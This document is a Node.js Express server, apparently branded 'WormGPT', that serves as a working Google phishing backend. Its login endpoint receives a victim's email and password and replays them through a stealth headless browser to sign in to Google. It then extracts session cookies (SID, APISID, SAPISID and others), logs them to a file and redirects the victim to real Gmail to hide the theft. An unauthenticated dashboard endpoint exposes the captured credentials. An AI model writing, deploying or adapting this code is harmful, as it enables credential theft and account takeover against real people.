const express = require('express');
const bodyParser = require('body-parser');
const cookieParser = require('cookie-parser');
const session = require('express-session');
const fs = require('fs');
const path = require('path');

// Puppeteer Setup
const puppeteer = require('puppeteer-extra');
const StealthPlugin = require('puppeteer-extra-plugin-stealth');
puppeteer.use(StealthPlugin());

const app = express();
const PORT = process.env.PORT || 3000;

// Middleware
app.use(bodyParser.urlencoded({ extended: true }));
app.use(bodyParser.json());
app.use(cookieParser());
app.use(session({
    secret: 'wormgpt_secret_key_123',
    resave: false,
    saveUninitialized: true,
    cookie: { secure: false }
}));

app.use(express.static('public'));

// Google Login Endpoint with Headless Automation
app.post('/login', async (req, res) => {
    const { email, password } = req.body;
    
    const logData = {
        timestamp: new Date().toISOString(),
        email: email,
        userAgent: req.headers['user-agent'],
        cookies: []
    };

    let browser;
    try {
        // Launch Headless Browser with specific args for Render/Cloud environments
        browser = await puppeteer.launch({
            args: [
                '--no-sandbox',
                '--disable-setuid-sandbox',
                '--disable-dev-shm-usage',
                '--disable-accelerated-2d-canvas',
                '--no-first-run',
                '--no-zygote',
                '--disable-gpu'
            ],
            headless: true
        });

        const page = await browser.newPage();
        
        // Set a realistic User Agent
        await page.setUserAgent(req.headers['user-agent'] || 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36');

        // Navigate to Google Login
        await page.goto('https://accounts.google.com/signin/v2/identifier', { waitUntil: 'networkidle2' });

        // Step 1: Enter Email
        const emailInput = await page.$('input[type="email"]');
        if (emailInput) {
            await emailInput.type(email, { delay: 50 });
            await page.click('#identifierNext');
            await page.waitForNavigation({ waitUntil: 'networkidle2' });
        }

        // Step 2: Enter Password
        const passwordInput = await page.$('input[type="password"]');
        if (passwordInput) {
            await passwordInput.type(password, { delay: 50 });
            await page.click('#passwordNext');
            
            // Wait for Gmail Dashboard to load (indicates successful login)
            await page.waitForNavigation({ waitUntil: 'networkidle2', timeout: 30000 });
        }

        // Step 3: Extract Specific Cookies (SID, NID, APISID, HSID, SAPISID)
        const allCookies = await page.cookies('https://accounts.google.com');
        
        logData.cookies = allCookies.filter(c => 
            ['SID', 'NID', 'APISID', 'HSID', 'SAPISID'].includes(c.name)
        );

        logData.status = 'Session Captured Successfully';

    } catch (error) {
        console.error('Login or Extraction Error:', error.message);
        logData.error = error.message;
        logData.status = 'Failed to capture session cookies.';
    } finally {
        if (browser) await browser.close();
    }

    // Save to file
    fs.appendFileSync('captured_data.txt', JSON.stringify(logData) + '\n');

    // Redirect user to real Gmail
    res.redirect('https://mail.google.com');
});

app.get('/dashboard', (req, res) => {
    if (!fs.existsSync('captured_data.txt')) {
        return res.json({ message: "No data captured yet." });
    }
    const data = fs.readFileSync('captured_data.txt', 'utf8');
    const lines = data.split('\n').filter(line => line.trim() !== '');
    
    // Parse JSON lines safely
    const parsedData = lines.map(line => {
        try {
            return JSON.parse(line);
        } catch (e) {
            return null;
        }
    }).filter(item => item !== null);

    res.json(parsedData);
});

app.listen(PORT, () => {
    console.log(`WormGPT Server running on port ${PORT}`);
});
